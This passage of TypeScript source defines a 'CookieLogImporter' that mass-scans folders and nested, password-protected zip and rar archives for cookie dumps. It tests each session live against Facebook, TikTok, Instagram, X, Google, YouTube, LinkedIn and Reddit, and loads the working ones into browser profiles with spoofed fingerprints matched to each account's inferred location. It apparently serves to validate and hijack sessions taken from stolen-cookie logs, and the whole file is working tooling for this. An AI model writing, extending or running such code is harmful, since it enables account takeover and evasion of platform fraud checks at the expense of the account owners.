  private parser = new CookieParser();
  private lastProgressAt = 0;
  private aborted = false;

  async run(options: CookieLogImportOptions, hooks: CookieLogHooks): Promise<CookieLogImportResult> {
    const startedAt = Date.now();
    this.aborted = false;
    // The password lives in this local for the length of the run. It is dropped
    // from the options object so nothing downstream can keep or log it.
    const password = options.password && options.password.length > 0 ? options.password : undefined;
    if ("password" in options) delete (options as { password?: string }).password;
    const state: ScanState = {
      scanned: 0,
      parsedSets: 0,
      candidates: [],
      errors: [],
      maxFiles: options.maxFiles && options.maxFiles > 0 ? options.maxFiles : 50_000,
      aborted: false,
      needsPassword: []
    };
    const concurrency = Math.max(1, Math.min(32, options.concurrency || 16));
    const progress = (event: Omit<CookieLogProgress, "scanned" | "candidates" | "tested" | "valid" | "imported" | "skipped">) =>
      this.emitProgress(options, {
        ...event,
        scanned: state.scanned,
        candidates: state.candidates.length,
        tested: state.candidates.filter((candidate) => candidate.tested).length,
        valid: state.candidates.filter((candidate) => candidate.valid).length,
        imported: 0,
        skipped: 0,
        elapsedMs: Date.now() - startedAt
      });

    state.onScan = (scanned) => progress({ phase: "scan", message: `Scanned ${scanned} files…` });
    progress({ phase: "scan", message: "Scanning cookie logs…" });

    for (const source of options.sources) {
      if (this.aborted || state.aborted || state.scanned >= state.maxFiles) break;
      try {
        const stat = await fs.promises.stat(source);
        if (stat.isDirectory()) {
          await this.scanDirectory(source, source, state, options, password, 0);
        } else if (source.toLowerCase().endsWith(".zip")) {
          await this.scanZipFile(source, source, state, options, 0, password);
        } else if (isRarPath(source)) {
          await this.scanRarFile(source, source, state, options, 0, password);
        } else {
          await this.scanFile(source, source, state, options);
        }
      } catch (error) {
        state.errors.push(`${source}: ${(error as Error).message}`);
      }
      progress({ phase: "scan", message: `Scanned ${state.scanned} files…` });
    }

    if (this.aborted || state.aborted) {
      return this.result(state, 0, 0, true);
    }

    // De-duplicate by account before spending time on online tests.
    const unique = new Map<string, Candidate>();
    for (const candidate of state.candidates) {
      const existing = unique.get(candidate.key);
      if (!existing || candidate.score > existing.score) unique.set(candidate.key, candidate);
    }
    const candidates = Array.from(unique.values());
    let duplicates = state.candidates.length - candidates.length;
    state.candidates = candidates;

    const validate = options.validate !== false;
    const networkCandidates = candidates.filter(
      (candidate) => validate && NETWORK_PLATFORMS.has(candidate.platform) && candidate.requiredPresent && !candidate.expired
    );
    const maxTests = options.maxNetworkTests && options.maxNetworkTests > 0 ? options.maxNetworkTests : 0;
    let tested = 0;

    if (validate) {
      progress({
        phase: "validate",
        toTest: Math.min(networkCandidates.length, maxTests || networkCandidates.length),
        message: `Testing ${Math.min(networkCandidates.length, maxTests || networkCandidates.length)} cookie sets…`
      });
      let index = 0;
      const worker = async () => {
        while (!this.aborted && !state.aborted) {
          const candidate = networkCandidates[index++];
          if (!candidate) return;
          if (maxTests && tested >= maxTests) return;
          tested++;
          const outcome = await this.validateCandidate(candidate);
          candidate.tested = true;
          candidate.valid = outcome.valid;
          // A validator that could not ask the site (rate limit) may still call
          // a set valid from cookie presence; that is not verification.
          candidate.verified = outcome.valid && outcome.verified === true;
          candidate.account = outcome.account || candidate.account;
          candidate.reason = outcome.reason;
          if (outcome.account) {
            candidate.displayName = this.displayName(
              candidate.platform,
              outcome.account,
              candidate.source,
              candidate.login
            );
          }
          progress({
            phase: "validate",
            toTest: Math.min(networkCandidates.length, maxTests || networkCandidates.length),
            current: candidate.source,
            message: `${tested}/${networkCandidates.length} tested · ${candidates.filter((item) => item.valid).length} valid`
          });
        }
      };
      await Promise.all(Array.from({ length: Math.min(concurrency, networkCandidates.length || 1) }, worker));
    }

    for (const candidate of candidates) {
      if (candidate.tested) continue;
      if (validate && NETWORK_PLATFORMS.has(candidate.platform) && maxTests && tested >= maxTests) {
        candidate.valid = false;
        candidate.reason = "not tested (network cap)";
        continue;
      }
      const problem = structuralProblem(candidate.platform, candidate.cookies);
      candidate.valid = !problem;
      candidate.reason = problem || (NETWORK_PLATFORMS.has(candidate.platform) ? "not tested online" : "structural check");
    }

    // Only keep sets with something worth importing, and strip dead/duplicate
    // cookies so a profile never carries a jar full of junk.
    const valid: Candidate[] = [];
    for (const candidate of candidates) {
      if (!candidate.valid) continue;
      const cookies = pruneCookies(candidate.platform, candidate.cookies);
      if (cookies.length === 0) {
        candidate.valid = false;
        candidate.reason = "nothing left after pruning";
        continue;
      }
      candidate.cookies = cookies;
      valid.push(candidate);
    }

    // "Verified only" is the strict contract: the site itself said the
    // session is logged in. A structural pass or a skipped online test is not
    // enough, because that is exactly how a dead set looked importable.
    if (options.requireVerified) {
      for (let index = valid.length - 1; index >= 0; index--) {
        if (!valid[index].verified) {
          valid[index].reason = valid[index].reason || "not verified online";
          valid.splice(index, 1);
        }
      }
    }

    const profiles: CookieLogProfileResult[] = [];
    let imported = 0;
    let skipped = candidates.length - valid.length;

    if (!options.dryRun) {
      const names = new Set((hooks.existingNames || []).map((name) => name.toLowerCase()));
      const accounts = new Set<string>(hooks.existingAccounts || []);
      for (const candidate of valid) {
        if (this.aborted || state.aborted) break;
        // A re-scan of the same folder must not create "Facebook · id #2".
        // The key is the clamped display name, which is also what the profile
        // is called, so it survives the 20-character name limit.
        const accountKey = `${candidate.platform}:${clampProfileName(candidate.displayName) || candidate.displayName}`;
        if (accounts.has(accountKey)) {
          duplicates++;
          skipped++;
          continue;
        }
        const name = this.uniqueName(candidate.displayName, names);
        names.add(name.toLowerCase());
        try {
          const geo = candidate.country
            ? { country: candidate.country, timezone: candidate.timezone, locale: candidate.locale }
            : undefined;
          const fingerprint = hooks.generateFingerprint ? hooks.generateFingerprint(geo || {}) : undefined;
          const note = noteFor(candidate);
          const profile = hooks.createProfile({
            name,
            note,
            icon: candidate.icon,
            fingerprintJson: fingerprint ? JSON.stringify(fingerprint) : undefined,
            expectedGeoJson: geo ? JSON.stringify(geo) : undefined,
            source: candidate.source
          });
          hooks.importCookies(profile.id, candidate.cookies);
          hooks.onProfileCreated?.(profile.id);
          accounts.add(accountKey);
          imported++;
          profiles.push({
            id: profile.id,
            name,
            platform: candidate.platform,
            account: candidate.account,
            country: candidate.country,
            timezone: candidate.timezone,
            locale: candidate.locale,
            cookieCount: candidate.cookies.length,
            source: candidate.source,
            icon: candidate.icon,
            note,
            verified: candidate.verified
          });
          this.emitProgress(options, {
            phase: "import",
            scanned: state.scanned,
            candidates: candidates.length,
            toTest: Math.min(networkCandidates.length, maxTests || networkCandidates.length),
            tested,
            valid: valid.length,
            imported,
            skipped,
            elapsedMs: Date.now() - startedAt,
            current: candidate.source,
            message: `Imported ${imported}/${valid.length}`
          });
        } catch (error) {
          skipped++;
          state.errors.push(`${candidate.source}: ${(error as Error).message}`);
        }
      }
    }

    this.emitProgress(options, {
      phase: "done",
      scanned: state.scanned,
      candidates: candidates.length,
      toTest: Math.min(networkCandidates.length, maxTests || networkCandidates.length),
      tested,
      valid: valid.length,
      imported,
      skipped,
      elapsedMs: Date.now() - startedAt,
      message: `Done in ${Math.round((Date.now() - startedAt) / 1000)}s`
    });

    return {
      scannedFiles: state.scanned,
      parsedSets: state.parsedSets,
      candidates: candidates.length,
      tested,
      valid: valid.length,
      verified: candidates.filter((candidate) => candidate.verified).length,
      imported,
      skipped,
      duplicates,
      profiles,
      candidatesSummary: this.summarize(candidates),
      errors: state.errors.slice(0, 200),
      needsPassword: state.needsPassword.length > 0 ? Array.from(new Set(state.needsPassword)) : undefined,
      aborted: this.aborted || state.aborted
    };
  }

  abort(): void {
    this.aborted = true;
  }

  private emitProgress(options: CookieLogImportOptions, event: CookieLogProgress): void {
    const now = Date.now();
    if (event.phase === "scan" || event.phase === "validate" || event.phase === "import" || event.phase === "done") {
      if (now - this.lastProgressAt < 200 && event.phase !== "done") return;
      this.lastProgressAt = now;
    }
    (options as CookieLogImportOptions & { onProgress?: (event: CookieLogProgress) => void }).onProgress?.(event);
  }

  private result(state: ScanState, imported: number, valid: number, aborted: boolean): CookieLogImportResult {
    return {
      scannedFiles: state.scanned,
      parsedSets: state.parsedSets,
      candidates: state.candidates.length,
      tested: state.candidates.filter((candidate) => candidate.tested).length,
      valid,
      imported,
      skipped: state.candidates.length - valid,
      duplicates: 0,
      profiles: [],
      candidatesSummary: this.summarize(state.candidates),
      errors: state.errors.slice(0, 200),
      needsPassword: state.needsPassword.length > 0 ? Array.from(new Set(state.needsPassword)) : undefined,
      aborted
    };
  }

  /**
   * Report whether the picked folders/zips can be read and which archives are
   * locked. Only the zip central directory is read, so this is fast.
   */
  async inspect(sources: string[]): Promise<CookieLogInspectResult> {
    const result: CookieLogInspectResult = { sources: [], needsPassword: false };
    for (const source of sources) {
      const entry: CookieLogInspectResult["sources"][number] = {
        source,
        kind: "missing",
        lockedArchives: []
      };
      try {
        const stat = await fs.promises.stat(source);
        if (stat.isDirectory()) {
          entry.kind = "folder";
          entry.lockedArchives = await this.findLockedZips(source, 0);
        } else if (source.toLowerCase().endsWith(".zip")) {
          entry.kind = "zip";
          if (await zipNeedsPassword(source)) entry.lockedArchives = [source];
        } else if (isRarPath(source)) {
          entry.kind = "archive";
          if (await rarNeedsPassword(source)) entry.lockedArchives = [source];
        } else {
          entry.kind = "file";
        }
      } catch {
        entry.kind = "missing";
      }
      if (entry.lockedArchives.length > 0) result.needsPassword = true;
      result.sources.push(entry);
    }
    return result;
  }

  /** Shallow walk for encrypted archives inside a folder. */
  private async findLockedZips(dir: string, depth: number): Promise<string[]> {
    const locked: string[] = [];
    if (depth > 2) return locked;
    let entries: fs.Dirent[];
    try {
      entries = await fs.promises.readdir(dir, { withFileTypes: true });
    } catch {
      return locked;
    }
    for (const entry of entries) {
      if (entry.name.startsWith(".")) continue;
      const fullPath = path.join(dir, entry.name);
      if (entry.isDirectory()) {
        locked.push(...(await this.findLockedZips(fullPath, depth + 1)));
      } else if (entry.isFile() && entry.name.toLowerCase().endsWith(".zip")) {
        try {
          if (await zipNeedsPassword(fullPath)) locked.push(fullPath);
        } catch {
          // An unreadable archive is reported by the scan, not here.
        }
      } else if (entry.isFile() && isRarPath(entry.name)) {
        try {
          if (await rarNeedsPassword(fullPath)) locked.push(fullPath);
        } catch {
          // 7-Zip missing or the archive is damaged; the scan reports it.
        }
      }
    }
    return locked;
  }

  private summarize(candidates: Candidate[]) {
    return candidates.slice(0, 10_000).map((candidate) => ({
      platform: candidate.platform,
      account: candidate.account,
      displayName: candidate.displayName,
      country: candidate.country,
      cookieCount: candidate.cookies.length,
      source: candidate.source,
      expiresAt: candidate.expiresAt,
      requiredPresent: candidate.requiredPresent,
      valid: candidate.valid,
      verified: candidate.verified,
      reason: candidate.reason
    }));
  }

  private async scanDirectory(
    dir: string,
    label: string,
    state: ScanState,
    options: CookieLogImportOptions,
    password?: string,
    depth = 0
  ): Promise<void> {
    if (state.scanned >= state.maxFiles) return;
    let entries: fs.Dirent[];
    try {
      entries = await fs.promises.readdir(dir, { withFileTypes: true });
    } catch (error) {
      state.errors.push(`${dir}: ${(error as Error).message}`);
      return;
    }
    for (const entry of entries) {
      if (state.scanned >= state.maxFiles) return;
      if (entry.name.startsWith(".") || entry.name === "node_modules") continue;
      const fullPath = path.join(dir, entry.name);
      if (entry.isDirectory()) {
        await this.scanDirectory(fullPath, `${label}/${entry.name}`, state, options, password, depth);
      } else if (entry.isFile()) {
        if (entry.name.toLowerCase().endsWith(".zip")) {
          await this.scanZipFile(fullPath, `${label}/${entry.name}`, state, options, depth, password);
        } else if (isRarPath(entry.name)) {
          await this.scanRarFile(fullPath, `${label}/${entry.name}`, state, options, depth, password);
        } else if (/\.(txt|json)$/i.test(entry.name)) {
          await this.scanFile(fullPath, `${label}/${entry.name}`, state, options);
        }
      }
    }
  }

  /**
   * RAR has no in-process reader, so unpack to a temp folder, scan it like any
   * other folder, then delete the copy.
   */
  private async scanRarFile(
    filePath: string,
    label: string,
    state: ScanState,
    options: CookieLogImportOptions,
    depth: number,
    password?: string
  ): Promise<void> {
    if (state.scanned >= state.maxFiles || depth > MAX_ZIP_DEPTH) return;
    let extracted: string | undefined;
    try {
      const stat = await fs.promises.stat(filePath);
      if (options.modifiedAfter && stat.mtimeMs < options.modifiedAfter) return;
      extracted = await extractRar(filePath, password);
      await this.scanDirectory(extracted, label, state, options, password, depth + 1);
    } catch (error) {
      if (error instanceof RarPasswordRequiredError || error instanceof RarPasswordInvalidError) {
        state.needsPassword.push(error.archive);
      }
      state.errors.push(`${label}: ${(error as Error).message}`);
    } finally {
      if (extracted) await removeExtracted(extracted);
    }
  }

  private async scanFile(filePath: string, label: string, state: ScanState, options: CookieLogImportOptions): Promise<void> {
    if (state.scanned >= state.maxFiles) return;
    try {
      const stat = await fs.promises.stat(filePath);
      if (options.modifiedAfter && stat.mtimeMs < options.modifiedAfter) {
        state.scanned++;
        return;
      }
      if (stat.size > MAX_FILE_BYTES) {
        state.scanned++;
        return;
      }
      const content = await fs.promises.readFile(filePath, "utf8");
      state.scanned++;
      if (state.scanned % 200 === 0) state.onScan?.(state.scanned);
      await this.consumeContent(content, label, state, options);
    } catch (error) {
      state.scanned++;
      state.errors.push(`${label}: ${(error as Error).message}`);
    }
  }

  private async scanZipFile(
    filePath: string,
    label: string,
    state: ScanState,
    options: CookieLogImportOptions,
    depth: number,
    password?: string
  ): Promise<void> {
    if (state.scanned >= state.maxFiles || depth > MAX_ZIP_DEPTH) return;
    try {
      const stat = await fs.promises.stat(filePath);
      if (options.modifiedAfter && stat.mtimeMs < options.modifiedAfter) return;
      const zip = await openZip(filePath, password);
      try {
        await this.scanZip(zip, label, state, options, depth, password);
      } finally {
        await zip.close();
      }
    } catch (error) {
      if (error instanceof ZipPasswordRequiredError || error instanceof ZipPasswordInvalidError) {
        state.needsPassword.push(error.archive);
      }
      state.errors.push(`${label}: ${(error as Error).message}`);
    }
  }

  private async scanZip(
    zip: ZipArchive,
    label: string,
    state: ScanState,
    options: CookieLogImportOptions,
    depth: number,
    password?: string
  ): Promise<void> {
    for (const entry of zip.entries) {
      if (state.scanned >= state.maxFiles) return;
      if (entry.directory) continue;
      const name = entry.name;
      const fullLabel = `${label}!${name}`;
      if (name.toLowerCase().endsWith(".zip")) {
        if (depth < MAX_ZIP_DEPTH) {
          try {
            const nested = await openZip(await zip.read(name), password, `${label}!${name}`);
            try {
              await this.scanZip(nested, fullLabel, state, options, depth + 1, password);
            } finally {
              await nested.close();
            }
          } catch (error) {
            if (error instanceof ZipPasswordRequiredError || error instanceof ZipPasswordInvalidError) {
              state.needsPassword.push(error.archive);
            }
            state.errors.push(`${fullLabel}: ${(error as Error).message}`);
          }
        }
        continue;
      }
      if (!/\.(txt|json)$/i.test(name)) continue;
      try {
        const data = await zip.read(name);
        if (data.length > MAX_FILE_BYTES) continue;
        state.scanned++;
        if (state.scanned % 200 === 0) state.onScan?.(state.scanned);
        await this.consumeContent(data.toString("utf8"), fullLabel, state, options);
      } catch (error) {
        if (error instanceof ZipPasswordRequiredError || error instanceof ZipPasswordInvalidError) {
          state.needsPassword.push(error.archive);
        }
        state.scanned++;
        state.errors.push(`${fullLabel}: ${(error as Error).message}`);
      }
    }
  }

  private async consumeContent(
    content: string,
    label: string,
    state: ScanState,
    options: CookieLogImportOptions
  ): Promise<void> {
    const sets = await this.extractSets(content, label);
    if (sets.length === 0) return;
    state.parsedSets += sets.length;
    for (const cookies of sets) {
      const platformHint = platformFromFilename(label);
      const groups = this.groupByPlatform(cookies, platformHint);
      for (const [platform, group] of groups) {
        if (options.platforms && options.platforms.length > 0 && !options.platforms.includes(platform)) continue;
        if (platform === "unknown" && group.length < 3) continue;
        const candidate = this.makeCandidate(platform, group, label, content);
        if (!candidate) continue;
        if (!candidate.requiredPresent) continue;
        state.candidates.push(candidate);
      }
    }
  }

  private async extractSets(content: string, label: string): Promise<ParsedCookie[][]> {
    const trimmed = content.trim();
    if (!trimmed) return [];

    if (trimmed.startsWith("[") || trimmed.startsWith("{")) {
      try {
        const json = JSON.parse(trimmed);
        const list = Array.isArray(json) ? json : Array.isArray(json?.cookies) ? json.cookies : null;
        if (list && list.length > 0) {
          const parsed = await this.parser.parse(trimmed, label);
          if (parsed.cookies.length > 0) return [parsed.cookies];
        }
      } catch {
        // Not JSON; fall through to Netscape.
      }
    }

    const blocks = splitNetscapeBlocks(content);
    const sets: ParsedCookie[][] = [];
    for (const block of blocks) {
      try {
        const parsed = await this.parser.parse(block, label);
        if (parsed.cookies.length > 0) sets.push(parsed.cookies);
      } catch {
        // A preamble-only chunk or a malformed block is not fatal.
      }
    }
    return sets;
  }

  private groupByPlatform(cookies: ParsedCookie[], hint?: CookiePlatform): Map<CookiePlatform, ParsedCookie[]> {
    if (hint && hint !== "unknown") {
      return new Map([[hint, cookies]]);
    }
    const groups = new Map<CookiePlatform, ParsedCookie[]>();
    for (const cookie of cookies) {
      const platform = platformFromDomain(cookie.domain) || "unknown";
      const list = groups.get(platform) || [];
      list.push(cookie);
      groups.set(platform, list);
    }
    if (groups.size > 1) {
      // Drop unrelated trackers when a clear platform group exists.
      const known = new Map(Array.from(groups.entries()).filter(([platform]) => platform !== "unknown"));
      if (known.size > 0) return known;
    }
    return groups;
  }

  private makeCandidate(
    platform: CookiePlatform,
    cookies: ParsedCookie[],
    source: string,
    text: string
  ): Candidate | undefined {
    if (cookies.length === 0) return undefined;
    const info = PLATFORM_INFO[platform];
    const account = accountFor(platform, cookies, text, source);
    const geo = inferGeo(cookies, text, source);
    const expiresAt = latestExpiry(cookies);
    const required = requiredPresent(platform, cookies);
    const expired = isExpiredSet(platform, cookies);
    const identityKeyValue = identityKey(platform, cookies, text, source);
    const score =
      (required ? 1e15 : 0) +
      (info.identity.filter((name) => cookies.some((cookie) => cookie.name === name)).length * 1e12) +
      cookies.length * 1e8 +
      Math.min(expiresAt || 0, 9e12);

    const login = PLATFORM_LOGIN[platform] || (platform === "unknown" ? dominantDomain(cookies) : undefined);
    let displayName = this.displayName(platform, account, source, login);
    if (platform === "unknown" && !account) {
      // Same site, different session: a short identity suffix keeps the name
      // unique (and therefore re-imports idempotent) without a token dump.
      // The host is shortened first, so the suffix never gets clamped away —
      // otherwise every session on a long domain collapsed into one name.
      const suffix = identityKeyValue.split(":").pop()?.slice(0, 5) || "";
      const host = (login || stem(source) || "cookies").toLowerCase();
      const budget = Math.max(1, PROFILE_NAME_MAX - suffix.length - 1);
      const shortHost = Array.from(host)
        .slice(0, budget)
        .join("")
        .replace(/[.\-_]+$/, "");
      displayName = `${shortHost || "cookies"} ${suffix}`.trim();
    }
    return {
      platform,
      cookies,
      source,
      key: identityKeyValue,
      account,
      displayName,
      country: geo.country,
      timezone: geo.timezone,
      locale: geo.locale,
      login,
      icon: info.icon,
      expiresAt,
      requiredPresent: required,
      expired,
      score: score + (identityKeyValue.length % 997),
      valid: false,
      tested: false,
      verified: false
    };
  }

  private displayName(
    platform: CookiePlatform,
    account: string | undefined,
    source: string,
    login?: string
  ): string {
    const label = PLATFORM_INFO[platform].label;
    if (account) {
      const cleaned = normalizeName(account).slice(0, 48);
      return `${label} · ${cleaned}`;
    }
    // For a site we do not know, its host beats a random log filename. It also
    // fits the 20-character name limit, so duplicates only add " #2".
    if (platform === "unknown" && login) return login;
    return `${label} · ${login || stem(source)}`;
  }

  private uniqueName(name: string, existing: Set<string>): string {
    const base = clampProfileName(normalizeName(name)) || "Cookie profile";
    if (!existing.has(base.toLowerCase())) return base;
    // Names are capped at PROFILE_NAME_MAX, so shrink the base before adding
    // the suffix, otherwise "#2" is trimmed off and the name collides again.
    for (let index = 2; index < 1000; index++) {
      const suffix = ` #${index}`;
      const trimmed = Array.from(base).slice(0, Math.max(1, PROFILE_NAME_MAX - suffix.length)).join("");
      const candidate = `${trimmed}${suffix}`;
      if (!existing.has(candidate.toLowerCase())) return candidate;
    }
    return clampProfileName(`${base} #${Date.now()}`);
  }

  private async validateCandidate(
    candidate: Candidate
  ): Promise<{ valid: boolean; account?: string; reason?: string; verified?: boolean }> {
    try {
      switch (candidate.platform) {
        case "facebook":
          return await this.validateFacebook(candidate);
        case "tiktok":
          return await this.validateTikTok(candidate);
        case "instagram":
          return await this.validateInstagram(candidate);
        case "twitter":
          return await this.validateTwitter(candidate);
        case "google":
          return await this.validateGoogle(candidate);
        case "youtube":
          return await this.validateYouTube(candidate);
        case "linkedin":
          return await this.validateLinkedIn(candidate);
        case "reddit":
          return await this.validateReddit(candidate);
        default:
          return {
            valid: candidate.requiredPresent && !candidate.expired,
            verified: false
          };
      }
    } catch (error) {
      return { valid: false, reason: (error as Error).message };
    }
  }

  private async retry<T>(work: () => Promise<T>): Promise<T> {
    try {
      return await work();
    } catch {
      await sleep(800);
      return work();
    }
  }

  private async validateFacebook(candidate: Candidate): Promise<{ valid: boolean; account?: string; reason?: string; verified?: boolean }> {
    const cUser = cookieValue(candidate.cookies, ["c_user"]);
    if (!cUser) return { valid: false, reason: "missing c_user" };
    const response = await this.retry(() =>
      fetchWithTimeout("https://www.facebook.com/me", {
        headers: browserHeaders(candidate.cookies, "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8"),
        redirect: "follow"
      })
    );
    const text = await response.text();
    const expired = /login_form|Log into Facebook|Log in to Facebook|name="login"/i.test(text);
    if (expired) return { valid: false, reason: "session expired" };
    // A live session can still land on a security checkpoint: Facebook knows
    // the account but refuses to let it in until the owner passes a check.
    // Counting that as "valid" is how a locked account looked importable.
    const checkpoint =
      /\/checkpoint\//.test(response.url || "") ||
      /suspicious activity|secure your account|pass a security check|confirm that this is your account|we've detected|we detected/i.test(
        text
      );
    if (checkpoint) return { valid: false, reason: "security checkpoint" };
    const loggedIn = response.status === 200 && text.includes(cUser);
    if (loggedIn) return { valid: true, account: cUser, verified: true };
    return { valid: false, reason: `HTTP ${response.status}` };
  }

  private async validateTikTok(candidate: Candidate): Promise<{ valid: boolean; account?: string; reason?: string; verified?: boolean }> {
    const response = await this.retry(() =>
      fetchWithTimeout(
        "https://www.tiktok.com/passport/web/account/info/?aid=1988&app_name=tiktok_web&device_platform=web_pc",
        {
          headers: browserHeaders(candidate.cookies, "application/json, text/plain, */*"),
          redirect: "follow"
        }
      )
    );
    const text = await response.text();
    let json: any = null;
    try {
      json = JSON.parse(text);
    } catch {
      return { valid: false, reason: `HTTP ${response.status}` };
    }
    const data = json?.data;
    const account = data?.username || data?.unique_id || data?.user_id_str || data?.user_id;
    if (json?.message === "success" && account) {
      return { valid: true, account: String(account), verified: true };
    }
    return {
      valid: false,
      reason: data?.description || data?.name || json?.message || `HTTP ${response.status}`
    };
  }

  private async validateInstagram(candidate: Candidate): Promise<{ valid: boolean; account?: string; reason?: string; verified?: boolean }> {
    const response = await this.retry(() =>
      fetchWithTimeout("https://www.instagram.com/api/v1/accounts/current_user/?edit=true", {
        headers: {
          ...browserHeaders(candidate.cookies, "*/*"),
          "x-ig-app-id": "936619743392459",
          "x-csrftoken": cookieValue(candidate.cookies, ["csrftoken"]) || "",
          "x-requested-with": "XMLHttpRequest",
          "sec-fetch-dest": "empty",
          "sec-fetch-mode": "cors",
          "sec-fetch-site": "same-origin"
        },
        redirect: "follow"
      })
    );
    const text = await response.text();
    let json: any = null;
    try {
      json = JSON.parse(text);
    } catch {
      return { valid: false, reason: `HTTP ${response.status}` };
    }
    const user = json?.user;
    if (json?.status === "ok" && user) {
      return { valid: true, account: user.username || String(user.pk || "") || undefined, verified: true };
    }
    return { valid: false, reason: json?.message || `HTTP ${response.status}` };
  }

  private async validateTwitter(candidate: Candidate): Promise<{ valid: boolean; account?: string; reason?: string; verified?: boolean }> {
    const ct0 = cookieValue(candidate.cookies, ["ct0"]);
    const response = await this.retry(() =>
      fetchWithTimeout("https://x.com/i/api/1.1/account/settings.json", {
        headers: {
          ...browserHeaders(candidate.cookies, "application/json, text/plain, */*"),
          authorization: `Bearer ${X_BEARER}`,
          "x-csrf-token": ct0 || "",
          "x-twitter-active-user": "yes",
          "x-twitter-auth-type": "OAuth2Session",
          "sec-fetch-dest": "empty",
          "sec-fetch-mode": "cors",
          "sec-fetch-site": "same-origin"
        },
        redirect: "follow"
      })
    );
    const text = await response.text();
    let json: any = null;
    try {
      json = JSON.parse(text);
    } catch {
      return { valid: false, reason: `HTTP ${response.status}` };
    }
    if (json?.screen_name) return { valid: true, account: json.screen_name, verified: true };
    return { valid: false, reason: json?.errors?.[0]?.message || `HTTP ${response.status}` };
  }

  private async validateLinkedIn(candidate: Candidate): Promise<{ valid: boolean; account?: string; reason?: string; verified?: boolean }> {
    const session = cookieValue(candidate.cookies, ["li_at"]);
    if (!session) return { valid: false, reason: "missing li_at" };
    const csrf = (cookieValue(candidate.cookies, ["JSESSIONID"]) || "").replace(/"/g, "");
    const response = await this.retry(() =>
      fetchWithTimeout("https://www.linkedin.com/voyager/api/me", {
        headers: {
          ...browserHeaders(candidate.cookies, "application/json"),
          "x-restli-protocol-version": "2.0.0",
          "x-li-lang": "en_US",
          ...(csrf ? { "csrf-token": csrf } : {})
        },
        redirect: "follow"
      })
    );
    const text = await response.text();
    let json: any = null;
    try {
      json = JSON.parse(text);
    } catch {
      // Fall through to the HTML check.
    }
    const mini = json?.miniProfile || json?.data?.miniProfile;
    const identifier = mini?.publicIdentifier || mini?.vanityName;
    if (response.status === 200 && identifier) {
      return { valid: true, account: String(identifier), verified: true };
    }
    const signedOut = /authwall|\/login|Sign in|Join LinkedIn/i.test(text) || /\/login/i.test(response.url || "");
    return { valid: false, reason: signedOut ? "session expired" : `HTTP ${response.status}` };
  }

  private async validateReddit(candidate: Candidate): Promise<{ valid: boolean; account?: string; reason?: string; verified?: boolean }> {
    const response = await this.retry(() =>
      fetchWithTimeout("https://www.reddit.com/api/v1/me.json", {
        headers: browserHeaders(candidate.cookies, "application/json"),
        redirect: "follow"
      })
    );
    const text = await response.text();
    let json: any = null;
    try {
      json = JSON.parse(text);
    } catch {
      return { valid: false, reason: `HTTP ${response.status}` };
    }
    if (response.status === 200 && json?.name) return { valid: true, account: String(json.name), verified: true };
    return { valid: false, reason: json?.message || json?.error || `HTTP ${response.status}` };
  }

  /**
   * The account list Chrome itself asks for. It answers with the signed-in
   * accounts, so an email in the body is proof the session is live; a page
   * without one is a dead set. `myaccount.google.com` rate-limits datacenter
   * IPs (HTTP 429), so it is only a fallback here.
   */
  private async googleAccount(candidate: Candidate): Promise<string | undefined> {
    const response = await this.retry(() =>
      fetchWithTimeout(
        "https://accounts.google.com/ListAccounts?gpsia=1&source=ChromiumBrowser&json=standard",
        {
          headers: {
            ...browserHeaders(candidate.cookies, "*/*"),
            origin: "https://accounts.google.com",
            referer: "https://accounts.google.com/",
            "x-same-domain": "1"
          },
          redirect: "follow"
        }
      )
    );
    if (response.status !== 200) return undefined;
    const text = await response.text();
    if (!text.includes("gaia.l.a.r")) return undefined;
    // The response escapes quotes as \x22, so match either form.
    const escaped = text.match(/\\x22([A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,})\\x22/);
    if (escaped) return escaped[1];
    const plain = text.match(/"([A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,})"/);
    return plain ? plain[1] : undefined;
  }

  private async validateGoogle(
    candidate: Candidate
  ): Promise<{ valid: boolean; account?: string; reason?: string; verified?: boolean }> {
    const listed = await this.googleAccount(candidate);
    if (listed) return { valid: true, account: listed, verified: true };

    // Google rate-limits account pages from datacenter IPs, especially when
    // many sets are tested at once. Back off and ask again; a 429 says
    // nothing about the session, and calling it "valid" is not verification.
    let response: Response | undefined;
    for (let attempt = 0; attempt < 3; attempt++) {
      response = await this.retry(() =>
        fetchWithTimeout("https://myaccount.google.com/", {
          headers: browserHeaders(candidate.cookies, "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8"),
          redirect: "follow"
        })
      );
      if (response.status !== 429) break;
      await sleep(1200 * (attempt + 1));
    }
    if (!response) return { valid: false, reason: "no response" };
    const text = await response.text();
    const finalUrl = response.url || "";
    if (response.status === 429) {
      return {
        valid: candidate.requiredPresent && !candidate.expired,
        account: candidate.account,
        reason: "rate limited (presence check)",
        verified: false
      };
    }
    const signedOut = /accounts\.google\.com\/(?:ServiceLogin|signin|v3\/signin|CookieMismatch)/i.test(finalUrl) ||
      /Sign in - Google Accounts/i.test(text);
    // A "verify it's you" challenge keeps the session alive but blocks it.
    if (/accounts\.google\.com\/.*challenge|challenge\/pwd|challenge\/ipp/i.test(finalUrl)) {
      return { valid: false, reason: "security challenge" };
    }
    if (response.status === 200 && !signedOut) {
      const email = emailFrom(text) || candidate.account;
      return { valid: true, account: email, verified: true };
    }
    return { valid: false, reason: signedOut ? "session expired" : `HTTP ${response.status}` };
  }

  /**
   * YouTube carries the Google session on its own domain, so a Google account
   * list cannot see it. The page states `"LOGGED_IN":true` when the jar is
   * authenticated; that is the platform answering, not a cookie count.
   */
  private async validateYouTube(
    candidate: Candidate
  ): Promise<{ valid: boolean; account?: string; reason?: string; verified?: boolean }> {
    const response = await this.retry(() =>
      fetchWithTimeout("https://www.youtube.com/", {
        headers: browserHeaders(candidate.cookies, "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8"),
        redirect: "follow"
      })
    );
    if (response.status !== 200) {
      return { valid: false, reason: `HTTP ${response.status}` };
    }
    const text = await response.text();
    if (/"LOGGED_IN":true/.test(text)) {
      const account = candidate.account || emailFrom(text);
      return { valid: true, account, verified: true };
    }
    return { valid: false, reason: "not logged in" };
  }
}

export function createCookieLogImporter(): CookieLogImporter {
  return new CookieLogImporter();
}
